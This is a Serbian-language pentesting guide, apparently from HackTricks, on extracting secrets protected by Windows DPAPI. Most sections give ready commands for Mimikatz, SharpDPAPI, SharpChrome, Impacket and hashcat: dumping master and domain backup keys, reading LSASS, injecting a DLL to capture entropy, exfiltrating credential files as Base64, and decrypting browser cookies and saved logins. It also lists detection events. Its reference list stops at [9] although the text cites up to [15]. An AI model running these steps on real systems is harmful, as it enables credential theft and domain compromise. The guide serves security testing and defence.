# <span class="translation-source-anchor" id="dpapi---extracting-passwords"></span>DPAPI – издвајање лозинки

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="what-is-dpapi"></span>Шта је DPAPI

API за заштиту података (DPAPI) се углавном користи у оперативном систему Windows за **симетрично шифровање асиметричних приватних кључева**, при чему се тајне корисника или система користе као значајан извор ентропије. Овај приступ поједностављује шифровање за програмере тако што им омогућава да шифрују податке помоћу кључа изведеног из тајни за пријављивање корисника или, у случају системског шифровања, из тајни за доменску аутентификацију система, чиме се програмери ослобађају потребе да сами управљају заштитом кључа за шифровање.

Најчешћи начин коришћења DPAPI-ја је преко функција **`CryptProtectData` и `CryptUnprotectData`** , које апликацијама омогућавају да шифрују и дешифрују податке користећи безбедносни контекст тренутно пријављеног процеса. Подразумевано, податке може да дешифрује само исти корисник или системски контекст који их је шифровао.<sup>[[2]](#references)[[3]](#references)</sup>

Ове функције прихватају и опциони **параметар ентропије** који се користи током шифровања и дешифровања. За дешифровање података заштићених опционом ентропијом неопходна је иста вредност ентропије.<sup>[[2]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="users-key-generation"></span>Генерисање корисничког кључа

DPAPI изводи вредност специфичну за корисника (често названу **предкључ**) из корисничких акредитива. Тачан начин извођења зависи од налога и верзије оперативног система. На пример, Impacket покушава један поступак заснован на HMAC-SHA1 и SHA-1 сажетку лозинке кодиране у UTF-16LE, други заснован на MD4/NT хешу лозинке и поступак заснован на PBKDF2-SHA256 за заштићене кориснике. Зато алати за рад ван мреже често могу да изведу потребне податке или из лозинке у отвореном тексту или из доступног NT хеша.<sup>[[2]](#references)[[10]](#references)</sup>

Ово је посебно занимљиво јер, ако нападач успе да прибави хеш лозинке корисника, може да:

- **дешифрује све податке шифроване помоћу DPAPI-ја** кључем тог корисника, без потребе да контактира било који API
- покуша да **разбије лозинку** ван мреже како би извео важећи DPAPI кључ

DPAPI за сваког корисника одржава један или више **главних кључева** , уместо да прави нови главни кључ за сваки заштићени блоб. Сваки главни кључ има **GUID** (глобално јединствени идентификатор), а шифровани блоб бележи који га главни кључ штити.<sup>[[2]](#references)</sup>

Главни кључеви се чувају у директоријуму **`%APPDATA%\Microsoft\Protect\<sid>\<guid>`** , где је `{SID}` безбедносни идентификатор корисника. Датотека главног кључа садржи материјал заштићен корисниковим **предкључем** и, за кориснике домена, материјал за опоравак заштићен **резервним кључем домена**.<sup>[[2]](#references)</sup>

Имајте на уму да се **кључ домена који се користи за шифровање главног кључа налази на контролерима домена и никада се не мења**, па ако нападач има приступ контролеру домена, може да преузме резервни кључ домена и дешифрује главне кључеве свих корисника у домену.<sup>[[2]](#references)</sup>

Заглавља шифрованих блобова садрже **GUID главног кључа** који је коришћен за шифровање података.

> [!TIP]
> Шифровани DPAPI блобови почињу са **`01 00 00 00`**

Проналажење главних кључева:

```bash
Get-ChildItem C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem C:\Users\USER\AppData\Local\Microsoft\Protect
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\{SID}
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\{SID}
```

Овако изгледа гомила главних кључева једног корисника:

![Šta je DPAPI – generisanje korisničkih ključeva: Ovako izgleda skup glavnih ključeva jednog korisnika](<../../images/image (1121).png>)

### <span class="translation-source-anchor" id="machinesystem-key-generation"></span>Generisanje ključeva za računar/sistem

Ovaj ključ računar koristi za šifrovanje podataka. Zasnovan je na **LSA tajni DPAPI_SYSTEM**, posebnom ključu kojem može da pristupi samo korisnik SYSTEM. Ovaj ključ se koristi za šifrovanje podataka kojima mora da može da pristupi sam sistem, kao što su akreditivi na nivou računara ili sistemske tajne.<sup>[[2]](#references)</sup>

Imajte na umu da ovi ključevi **nemaju rezervnu kopiju na domenu** , pa su dostupni samo lokalno:

- **Mimikatz** može da im pristupi izdvajanjem LSA tajni pomoću komande: `mimikatz lsadump::secrets`
- Tajna se čuva u registru, pa administrator može da **izmeni DACL dozvole da bi joj pristupio**. Putanja u registru je: `HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets\DPAPI_SYSTEM`
- Moguće je i izdvajanje van mreže iz košnica registra. Na primer, kao administrator na ciljnom računaru sačuvajte košnice i iznesite ih:

```cmd
reg save HKLM\SYSTEM C:\Windows\Temp\system.hiv
reg save HKLM\SECURITY C:\Windows\Temp\security.hiv
```

Zatim na računaru za analizu izdvojite LSA tajnu DPAPI_SYSTEM iz košnica i upotrebite je za dešifrovanje DPAPI objekata u opsegu računara (na primer, akreditiva aplikacija ili Wi-Fi profila zaštićenih na nivou računara):

```text
mimikatz lsadump::secrets /system:C:\path\system.hiv /security:C:\path\security.hiv
# Look for the DPAPI_SYSTEM secret in the output
```

Primer DPAPI-ja specifičan za Veeam:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

### <span class="translation-source-anchor" id="protected-data-by-dpapi"></span>Podaci zaštićeni pomoću DPAPI-ja

Lični podaci zaštićeni pomoću DPAPI-ja obuhvataju:

- Windows akreditivi
- Lozinke i podaci za automatsko popunjavanje u pregledačima Internet Explorer i Google Chrome
- Lozinke za e-poštu i interne FTP naloge u aplikacijama kao što su Outlook i Windows Mail
- Lozinke za deljene fascikle, resurse, bežične mreže i Windows Vault, uključujući ključeve za šifrovanje
- Lozinke za veze sa udaljenom radnom površinom, .NET Passport i privatni ključevi za različite namene šifrovanja i autentifikacije
- Mrežne lozinke kojima upravlja Credential Manager i lični podaci u aplikacijama koje koriste CryptProtectData, kao što su Skype, MSN Messenger i druge
- Šifrovani blokovi podataka u registru
- ...

Podaci zaštićeni na nivou sistema obuhvataju:
- Lozinke za Wi-Fi
- ...

Lozinke za zakazane zadatke predstavljaju zasebno pitanje u vezi sa LSA tajnama. Zadatak registrovan sa [tipom prijavljivanja pomoću lozinke](https://learn.microsoft.com/en-us/windows/win32/api/taskschd/ne-taskschd-task_logon_type) može da sačuva lozinku za oporavak lokalnog administratorskog/SYSTEM naloga; zadatak sa S4U ili interaktivnim tokenom ne potvrđuje da je lozinka sačuvana. Glavni nalog zadatka i tip prijavljivanja pouzdaniji su pokazatelji od samog naziva naloga pod kojim se zadatak izvršava.

### <span class="translation-source-anchor" id="master-key-extraction-options"></span>Opcije za izdvajanje glavnog ključa

- Ako korisnik ima administratorske privilegije za domen, može da pristupi **rezervnom ključu domena** i dešifruje sve glavne ključeve korisnika u domenu:

```bash
# Mimikatz
lsadump::backupkeys /system:<DOMAIN CONTROLLER> /export

# SharpDPAPI
SharpDPAPI.exe backupkey [/server:SERVER.domain] [/file:key.pvk]
```

- Uz lokalne administratorske privilegije moguće je **pristupiti LSASS memoriji** radi izdvajanja DPAPI glavnih ključeva svih prijavljenih korisnika i SYSTEM ključa.

```bash
# Mimikatz
mimikatz sekurlsa::dpapi
```

- Ako korisnik ima lokalne administratorske privilegije, može da pristupi **DPAPI_SYSTEM LSA tajni** i dešifruje glavne ključeve računara:

```bash
# Mimikatz
lsadump::secrets /system:DPAPI_SYSTEM /export
```

- Ako su poznati korisnička lozinka ili NTLM heš, možete **direktno dešifrovati glavne ključeve korisnika**:

```bash
# Mimikatz
dpapi::masterkey /in:<C:\PATH\MASTERKEY_LOCATON> /sid:<USER_SID> /password:<USER_PLAINTEXT> /protected

# SharpDPAPI
SharpDPAPI.exe masterkeys /password:PASSWORD
```

- Ako ste prijavljeni kao korisnik, moguće je zatražiti od DC-a **rezervni ključ za dešifrovanje glavnih ključeva putem RPC-a**. Ako ste lokalni administrator, a korisnik je prijavljen, možete za to **preuzeti njegov token sesije** :

```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```


## <span class="translation-source-anchor" id="list-vault"></span>Prikaži trezor

```bash
# From cmd
vaultcmd /listcreds:"Windows Credentials" /all

# From mimikatz
mimikatz vault::list
```

## <span class="translation-source-anchor" id="access-dpapi-encrypted-data"></span>Pristup DPAPI-jem šifrovanim podacima

### <span class="translation-source-anchor" id="find-dpapi-encrypted-data"></span>Pronađi DPAPI-jem šifrovane podatke

Uobičajene **datoteke zaštićene** za korisnike nalaze se u:

- `C:\Users\username\AppData\Roaming\Microsoft\Protect\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Credentials\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Vault\*`
- Proverite i tako što ćete u gornjim putanjama zameniti `\Roaming\` sa `\Local\`.

Primeri enumeracije:

```bash
dir /a:h C:\Users\username\AppData\Local\Microsoft\Credentials\
dir /a:h C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

[**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI) može da pronađe DPAPI-jem šifrovane blobove u sistemu datoteka, registru i B64 blobove:<sup>[[12]](#references)</sup>

```bash
# Search blobs in the registry
search /type:registry [/path:HKLM] # Search complete registry by default

# Search blobs in folders
search /type:folder /path:C:\path\to\folder
search /type:folder /path:C:\Users\username\AppData\

# Search a blob inside a file
search /type:file /path:C:\path\to\file

# Search a blob inside B64 encoded data
search /type:base64 [/base:<base64 string>]
```

Imajte na umu da se [**SharpChrome**](https://github.com/GhostPack/SharpDPAPI) (iz istog repozitorijuma) može koristiti za dešifrovanje osetljivih podataka, poput kolačića, pomoću DPAPI-ja.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="chromiumedgeelectron-quick-recipes-sharpchrome"></span>Brzi recepti za Chromium/Edge/Electron (SharpChrome)

- Trenutni korisnik, interaktivno dešifrovanje sačuvanih prijava/kolačića (radi čak i sa kolačićima vezanim za aplikaciju u Chrome-u 127+ jer se dodatni ključ dobavlja iz Upravljača akreditivima korisnika pri pokretanju u kontekstu korisnika):

```cmd
SharpChrome logins  /browser:edge  /unprotect
SharpChrome cookies /browser:chrome /format:csv /unprotect
```

- Analiza van mreže kada imate samo datoteke. Najpre izdvojite AES ključ stanja iz profila „Local State“, a zatim ga upotrebite za dešifrovanje baze podataka kolačića:

```cmd
# Dump the AES state key from Local State (DPAPI will be used if running as the user)
SharpChrome statekeys /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Local State" /unprotect
# Copy the hex state key value (e.g., "48F5...AB") and pass it to cookies
SharpChrome cookies /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Cookies" /statekey:48F5...AB /format:json
```

- Triage na nivou domena/udaljeni triage kada imate rezervni DPAPI ključ domena (PVK) i administratorska prava na ciljnom hostu:

```cmd
SharpChrome cookies /server:HOST01 /browser:edge /pvk:BASE64
SharpChrome logins  /server:HOST01 /browser:chrome /pvk:key.pvk
```

- Ako imate korisnikov DPAPI preključ/credkey (iz LSASS-a), možete preskočiti razbijanje lozinke i direktno dešifrovati podatke profila:

```cmd
# For SharpChrome use /prekey; for SharpDPAPI use /credkey
SharpChrome cookies /browser:edge /prekey:SHA1_HEX
SharpDPAPI.exe credentials /credkey:SHA1_HEX
```

Napomene
- Novije verzije Chrome-a/Edge-a mogu da čuvaju određene kolačiće koristeći šifrovanje „App-Bound“. Ti kolačići ne mogu da se dešifruju van mreže bez dodatnog ključa za App-Bound; pokrenite SharpChrome u kontekstu ciljnog korisnika da biste ga automatski pribavili. Pogledajte dole navedeni blog o bezbednosti Chrome-a.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="access-keys-and-data"></span>Pristup ključevima i podacima

- **Koristite SharpDPAPI** da biste pribavili akreditive iz DPAPI-jem šifrovanih datoteka u trenutnoj sesiji:

```bash
# Decrypt user data
## Note that 'triage' is like running credentials, vaults, rdg and certificates
SharpDPAPI.exe [credentials|vaults|rdg|keepass|certificates|triage] /unprotect

# Decrypt machine data
SharpDPAPI.exe machinetriage 
```

- **Pribavite informacije o akreditivima** , poput šifrovanih podataka i guidMasterKey vrednosti.<sup>[[3]](#references)</sup>

```bash
mimikatz dpapi::cred /in:C:\Users\<username>\AppData\Local\Microsoft\Credentials\28350839752B38B238E5D56FDD7891A7

[...]
guidMasterKey      : {3e90dd9e-f901-40a1-b691-84d7f647b8fe}
[...]
pbData             : b8f619[...snip...]b493fe
[..]
```

- **Pristupite glavnim ključevima**:

Dešifrujte glavni ključ korisnika tako što ćete zatražiti **rezervni ključ domena** putem RPC-a:
```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```

Alat **SharpDPAPI** podržava i sledeće argumente za dešifrovanje glavnog ključa (imajte na umu da se pomoću `/rpc` može pribaviti rezervni ključ domena, pomoću `/password` koristiti lozinka u otvorenom tekstu, a pomoću `/pvk` navesti datoteka privatnog ključa DPAPI domena...):<sup>[[12]](#references)</sup>

```
/target:FILE/folder     -   triage a specific masterkey, or a folder full of masterkeys (otherwise triage local masterkeys)
/pvk:BASE64...          -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk            -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X             -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X                 -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X              -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                    -   decrypt the target user's masterkeys by asking domain controller to do so
/server:SERVER          -   triage a remote server, assuming admin access
/hashes                 -   output usermasterkey file 'hashes' in JTR/Hashcat format (no decryption)
```

- **Dešifrujte podatke pomoću glavnog ključa**:

```bash
# Mimikatz
dpapi::cred /in:C:\path\to\encrypted\file /masterkey:<MASTERKEY>

# SharpDPAPI
SharpDPAPI.exe /target:<FILE/folder> /ntlm:<NTLM_HASH>
```

Alat **SharpDPAPI** podržava i sledeće argumente za dešifrovanje stavki `credentials|vaults|rdg|keepass|triage|blob|ps` (imajte na umu da se pomoću `/rpc` može pribaviti rezervni ključ domena, pomoću `/password` koristiti lozinka u otvorenom tekstu, pomoću `/pvk` navesti datoteka privatnog ključa DPAPI domena, a pomoću `/unprotect` koristiti sesiju trenutnog korisnika...):<sup>[[12]](#references)</sup>

```
Decryption:
/unprotect          -   force use of CryptUnprotectData() for 'ps', 'rdg', or 'blob' commands
/pvk:BASE64...      -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk        -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X         -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X             -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X          -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                -   decrypt the target user's masterkeys by asking domain controller to do so
GUID1:SHA1 ...      -   use a one or more GUID:SHA1 masterkeys for decryption
/mkfile:FILE        -   use a file of one or more GUID:SHA1 masterkeys for decryption

Targeting:
/target:FILE/folder -   triage a specific 'Credentials','.rdg|RDCMan.settings', 'blob', or 'ps' file location, or 'Vault' folder
/server:SERVER      -   triage a remote server, assuming admin access
                        Note: must use with /pvk:KEY or /password:X
                        Note: not applicable to 'blob' or 'ps' commands
```

- Direktno korišćenje DPAPI prekljuca/credkey vrednosti (lozinka nije potrebna)

Ako možete da napravite ispis LSASS-a, Mimikatz često otkriva DPAPI ključ specifičan za prijavu, koji se može upotrebiti za dešifrovanje glavnih ključeva korisnika bez poznavanja lozinke u otvorenom tekstu. Prosledite ovu vrednost direktno alatu:

```cmd
# SharpDPAPI accepts the "credkey" (domain or local SHA1)
SharpDPAPI.exe triage /credkey:SHA1_HEX

# SharpChrome accepts the same value as a "prekey"
SharpChrome logins /browser:edge /prekey:SHA1_HEX
```


- Dešifrujte podatke pomoću **sesije trenutnog korisnika**:

```bash
# Mimikatz
dpapi::blob /in:C:\path\to\encrypted\file /unprotect

# SharpDPAPI
SharpDPAPI.exe blob /target:C:\path\to\encrypted\file /unprotect
```

---

### <span class="translation-source-anchor" id="offline-decryption-with-impacket-dpapipy"></span>Dešifrovanje van mreže pomoću Impacket dpapi.py

Ako imate SID i lozinku (ili NT heš) korisnika žrtve, možete u potpunosti van mreže da dešifrujete DPAPI glavne ključeve i blobove upravljača akreditivima pomoću Impacket-ovog dpapi.py.<sup>[[10]](#references)[[11]](#references)</sup>

- Identifikujte artefakte na disku:
  - Blob(ovi) upravljača akreditivima: %APPDATA%\Microsoft\Credentials\<hex>
  - Odgovarajući glavni ključ: %APPDATA%\Microsoft\Protect\<SID>\{GUID}

- Ako je prenos datoteka nepouzdan, kodirajte datoteke u Base64 na računaru i kopirajte izlaz:

```powershell
# Base64-encode files for copy/paste exfil
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Credentials\C8D69E...B9"))
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Protect\<SID>\556a2412-1275-4ccf-b721-e6a0b4f90407"))
```

- Dešifrujte glavni ključ pomoću SID-a i lozinke/heša korisnika:

```bash
# Plaintext password
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -password 'UserPassword!'

# Or with NT hash
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -key 0x<NTLM_HEX>
```

- Upotrebite dešifrovani glavni ključ da biste dešifrovali blob akreditiva:

```bash
python3 dpapi.py credential -file C8D69EBE9A43E9DEBF6B5FBD48B521B9 -key 0x<MASTERKEY_HEX>
# Expect output like: Type=CRED_TYPE_DOMAIN_PASSWORD; Target=Domain:target=DOMAIN
# Username=<user> ; Password=<cleartext>
```

Ovim postupkom se često povrate akreditivi domena koje su sačuvale aplikacije pomoću Windows upravljača akreditivima, uključujući administrativne naloge (npr. `*_adm`).

---

### <span class="translation-source-anchor" id="handling-optional-entropy-third-party-entropy"></span>Obrada opcionog entropijskog podatka („entropija treće strane“)

Neke aplikacije prosleđuju dodatnu vrednost **entropije** funkciji `CryptProtectData`. Bez ove vrednosti blob se ne može dešifrovati, čak ni kada je poznat ispravan glavni ključ. Zato je pribavljanje entropije neophodno pri ciljanju akreditiva zaštićenih na ovaj način (npr. Microsoft Outlook, neki VPN klijenti).

[**EntropyCapture**](https://github.com/SpecterOps/EntropyCapture) (2022) je DLL u korisničkom režimu koji presreće DPAPI funkcije unutar ciljnog procesa i transparentno beleži svaku prosleđenu opcionu entropiju. Pokretanjem EntropyCapture-a u režimu **ubacivanja DLL-a** u procese kao što su `outlook.exe` ili `vpnclient.exe` dobija se datoteka koja povezuje svaki entropijski bafer sa pozivajućim procesom i blobom. Забележена ентропија се касније може проследити алату **SharpDPAPI** (`/entropy:`) или алату **Mimikatz** (`/entropy:<file>`) ради дешифровања података.<sup>[[6]](#references)</sup>

```powershell
# Inject EntropyCapture into the current user's Outlook
InjectDLL.exe -pid (Get-Process outlook).Id -dll EntropyCapture.dll

# Later decrypt a credential blob that required entropy
SharpDPAPI.exe blob /target:secret.cred /entropy:entropy.bin /ntlm:<hash>
```


### <span class="translation-source-anchor" id="cracking-masterkeys-offline-hashcat--dpapisnoop"></span>Разбијање главних кључева ван мреже (Hashcat и DPAPISnoop)

Microsoft је увео формат главног кључа **контекста 3** почев од Windows 10 v1607 (2016). Верзија `hashcat` 6.2.6 (децембар 2023) додала је режиме хеширања **22100** (главни кључ DPAPI v1, контекст **22101** (контекст 1) и **22102** (контекст 3), који омогућавају разбијање корисничких лозинки уз GPU убрзање, директно из датотеке главног кључа. Нападачи стога могу да изводе нападе помоћу речника или грубом силом без интеракције са циљним системом.<sup>[[7]](#references)</sup>

`DPAPISnoop` (2024) аутоматизује овај поступак:

```bash
# Parse a whole Protect folder, generate hashcat format and crack
DPAPISnoop.exe masterkey-parse C:\Users\bob\AppData\Roaming\Microsoft\Protect\<sid> --mode hashcat --outfile bob.hc
hashcat -m 22102 bob.hc wordlist.txt -O -w4
```

Алат такође може да рашчлани Credential и Vault објекте, дешифрује их помоћу разбијених кључева и извезе лозинке у отвореном тексту.<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="access-other-machine-data"></span>Приступ подацима других машина

У алатима **SharpDPAPI и SharpChrome** можете да наведете опцију **`/server:HOST`** да бисте приступили подацима удаљене машине. Наравно, морате имати могућност приступа тој машини; у следећем примеру претпоставља се да је **познат кључ за шифровање резервне копије домена**:

```bash
SharpDPAPI.exe triage /server:HOST /pvk:BASE64
SharpChrome cookies /server:HOST /pvk:BASE64
```

### <span class="translation-source-anchor" id="ssrs-report-server-database-connection"></span>Веза са базом података сервера извештаја SSRS

На серверу са SQL Server Reporting Services (SSRS), датотека `RSReportServer.config` може да садржи шифровани `<Dsn>` за базу података сервера извештаја.<sup>[[15]](#references)</sup> SSRS штити ова подешавања везе кључем **на нивоу локалне машине**; акредитиви за спољне изворе података извештаја шифрују се у бази података сервера извештаја помоћу њеног симетричног кључа.<sup>[[14]](#references)</sup>

У описаном случају, нападач је издвојио `Dsn` и покушао да дешифрује његове Base64-декодиране бајтове помоћу `ProtectedData.Unprotect` и опсега `LocalMachine`.<sup>[[13]](#references)</sup>

Уз приступ за читање конфигурационе датотеке SSRS-а на машини која ју је заштитила, пронађите стварну путању инстанце и прегледајте вредност. Наведена путања односи се на SSRS 2017 и новије верзије; заштита на нивоу машине не захтева контекст сервисног налога SSRS-а.<sup>[[14]](#references)[[15]](#references)</sup>

```powershell
$path = 'C:\Program Files\Microsoft SQL Server Reporting Services\SSRS\ReportServer\rsreportserver.config'
$config = Get-Content $path -Raw
$b64 = [regex]::Match($config, '<Dsn>([^<]+)</Dsn>').Groups[1].Value
$blob = [Convert]::FromBase64String($b64)
$plain = [Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'LocalMachine')
[Text.Encoding]::UTF8.GetString($plain)
```

Празан или непостојећи `Dsn` не оставља овој методи ништа за дешифровање.<sup>[[15]](#references)</sup> Дешифровани нискицa везе **не** мора нужно да садржи лозинку која се може поново користити: SSRS може да користи свој сервисни налог, или конфигурисани доменски налог може да има засебна подешавања `LogonUser`, `LogonDomain` и `LogonCred`.<sup>[[15]](#references)</sup> Само копирање шифроване вредности на другу машину не даје тој машини заштитни кључ изворног хоста.<sup>[[14]](#references)</sup>

За друге начине приступа SQL Server-у погледајте [тестирање безбедности MSSQL-а](../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/).

## <span class="translation-source-anchor" id="other-tools"></span>Ostali alati

### HEKATOMB

[**HEKATOMB**](https://github.com/Processus-Thief/HEKATOMB) је алат који аутоматизује издвајање свих корисника и рачунара из LDAP директоријума, као и издвајање резервног кључа контролера домена преко RPC-а. Скрипта затим разрешава IP адресе свих рачунара и покреће smbclient на сваком од њих како би преузела све DPAPI објекте свих корисника и дешифровала све помоћу резервног кључа домена.

`python3 hekatomb.py -hashes :ed0052e5a66b1c8e942cc9481a50d56 DOMAIN.local/administrator@10.0.0.1 -debug -dnstcp`

На основу листе рачунара издвојене из LDAP-а можете да пронађете сваку подмрежу, чак и ако за њу нисте знали !

### DonPAPI 2.x (2024-05)

[**DonPAPI**](https://github.com/login-securite/DonPAPI) може аутоматски да извуче тајне заштићене DPAPI-јем. Издање 2.x донело је следеће:<sup>[[9]](#references)</sup>

* Paralelno prikupljanje blobova sa stotina hostova
* Parsiranje glavnih ključeva za **kontekst 3** i integracija automatskog razbijanja pomoću Hashcat-a
* Podrška za Chrome kolačiće šifrovane pomoću „App-Bound“ (pogledajte sledeći odeljak)
* Novi režim **`--snapshot`** za ponovljeno proveravanje krajnjih tačaka i poređenje novokreiranih blobova 

### DPAPISnoop

[**DPAPISnoop**](https://github.com/Leftp/DPAPISnoop) je C# parser za datoteke glavnih ključeva, akreditiva i trezora koji može da generiše formate za Hashcat/JtR i po želji automatski pokrene razbijanje. U potpunosti podržava formate glavnih ključeva za računar i korisnika do Windowsa 11 24H1.<sup>[[8]](#references)</sup>


## <span class="translation-source-anchor" id="common-detections"></span>Uobičajene detekcije

- Pristup datotekama u direktorijumima `C:\Users\*\AppData\Roaming\Microsoft\Protect\*`, `C:\Users\*\AppData\Roaming\Microsoft\Credentials\*` i drugim direktorijumima povezanim sa DPAPI-jem.
    - Naročito preko mrežnog deljenog resursa kao što su **C$** ili **ADMIN$**.
- Upotreba alata **Mimikatz**, **SharpDPAPI** ili sličnih za pristup memoriji LSASS-a ili izbacivanje glavnih ključeva.
- Događaj **4662**: *Operacija je izvršena nad objektom* – može se povezati sa pristupom objektu **`BCKUPKEY`** .
- Događaj **4673/4674** kada proces zatraži privilegiju *SeTrustedCredManAccessPrivilege* (Upravljač akreditivima)

---
### <span class="translation-source-anchor" id="2023-2025-vulnerabilities--ecosystem-changes"></span>Ranjivosti iz perioda 2023–2025. i promene u ekosistemu

* **CVE-2023-36004 – lažiranje bezbednog kanala Windows DPAPI-ja** (novembar 2023). Napadač sa mrežnim pristupom mogao je da navede člana domena da preuzme zlonamerni rezervni ključ DPAPI-ja, čime bi omogućio dešifrovanje korisničkih glavnih ključeva. Ispravljeno kumulativnom ispravkom iz novembra 2023. – administratori treba da obezbede da kontroleri domena i radne stanice imaju instalirane sve ispravke.<sup>[[4]](#references)</sup>
* **Chrome 127 je uveo šifrovanje kolačića „App-Bound“** (jul 2024), koje je zamenilo nasleđenu zaštitu zasnovanu samo na DPAPI-ju dodatnim ključem sačuvanim u korisnikovom **Upravljaču akreditivima**. Za dešifrovanje kolačića van mreže sada su potrebni i glavni ključ DPAPI-ja i **ključ vezan za aplikaciju, obmotan pomoću GCM-a**. SharpChrome v2.3 i DonPAPI 2.x mogu da preuzmu dodatni ključ kada rade u kontekstu korisnika.<sup>[[5]](#references)</sup>


### <span class="translation-source-anchor" id="case-study-zscaler-client-connector--custom-entropy-derived-from-sid"></span>Studija slučaja: Zscaler Client Connector – prilagođeni entropijski podatak izveden iz SID-a

Zscaler Client Connector čuva nekoliko konfiguracionih datoteka u direktorijumu `C:\ProgramData\Zscaler` (npr. `config.dat`, `users.dat`, `*.ztc`, `*.mtt`, `*.mtc`, `*.mtp`).  Svaka datoteka je šifrovana pomoću **DPAPI-ja (opseg računara)** , ali dobavljač koristi **prilagođeni entropijski podatak** koji se *izračunava u toku rada* umesto da se čuva na disku.<sup>[[1]](#references)</sup>

Entropija se ponovo dobija iz dva elementa:

1. Tajno kodiranog niza ugrađenog u `ZSACredentialProvider.dll`.
2. **SID** Windows налога коме припада конфигурација.

Алгоритам који имплементира DLL еквивалентан је следећем:

```csharp
byte[] secret = Encoding.UTF8.GetBytes(HARDCODED_SECRET);
byte[] sid    = Encoding.UTF8.GetBytes(CurrentUserSID);

// XOR the two buffers byte-by-byte
byte[] tmp = new byte[secret.Length];
for (int i = 0; i < secret.Length; i++)
    tmp[i] = (byte)(sid[i] ^ secret[i]);

// Split in half and XOR both halves together to create the final entropy buffer
byte[] entropy = new byte[tmp.Length / 2];
for (int i = 0; i < entropy.Length; i++)
    entropy[i] = (byte)(tmp[i] ^ tmp[i + entropy.Length]);
```

Пошто је тајна уграђена у DLL који се може прочитати са диска, **сваки локални нападач са SYSTEM привилегијама може поново да генерише ентропију за било који SID** и дешифрује blob-ове ван мреже:

```csharp
byte[] blob = File.ReadAllBytes(@"C:\ProgramData\Zscaler\<SID>++config.dat");
byte[] clear = ProtectedData.Unprotect(blob, RebuildEntropy(secret, sid), DataProtectionScope.LocalMachine);
Console.WriteLine(Encoding.UTF8.GetString(clear));
```

Дешифровањем се добија комплетна JSON конфигурација, укључујући сваку **проверу стања уређаја** и њену очекивану вредност – информације које су веома вредне при покушајима заобилажења провера на страни клијента.

> САВЕТ: остали шифровани артефакти (`*.mtt`, `*.mtp`, `*.mtc`, `*.ztc`) заштићени су помоћу DPAPI-ја **без** ентропије (`16` нултих бајтова). Зато се могу директно дешифровати помоћу `ProtectedData.Unprotect` када се добију SYSTEM привилегије.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Synacktiv – Треба ли веровати нултом поверењу? Заобилажење Zscaler провера стања уређаја](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [2] [DPAPI тајне. Безбедносна анализа и опоравак података у DPAPI-ју](https://www.passcape.com/index.php?section=docsys&cmd=details&id=28#13)
- [3] [Читање DPAPI шифрованих тајни помоћу алата Mimikatz и C++-а](https://www.ired.team/offensive-security/credential-access-and-credential-dumping/reading-dpapi-encrypted-secrets-with-mimikatz-and-c++#using-dpapis-to-encrypt-decrypt-data-in-c)
- [4] [CVE-2023-36004 – рањивост лажирања у Windows DPAPI-ју (Data Protection Application Programming Interface)](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-36004)
- [5] [Побољшање безбедности Chrome колачића у оперативном систему Windows](https://security.googleblog.com/2024/07/improving-security-of-chrome-cookies-on.html)
- [6] [EntropyCapture: једноставно издвајање опционалне DPAPI ентропије](https://specterops.io/blog/2022/05/18/entropycapture-simple-extraction-of-dpapi-optional-entropy/)
- [7] [Белешке о издању hashcat v6.2.6](https://github.com/Hashcat/Hashcat/releases/tag/v6.2.6)
- [8] [DPAPISnoop – GitHub репозиторијум](https://github.com/Leftp/DPAPISnoop)
- [9] [DonPAPI 2.0.1 – страница пројекта на PyPI-ју](https://pypi.org/project/donpapi/2.0.0/)
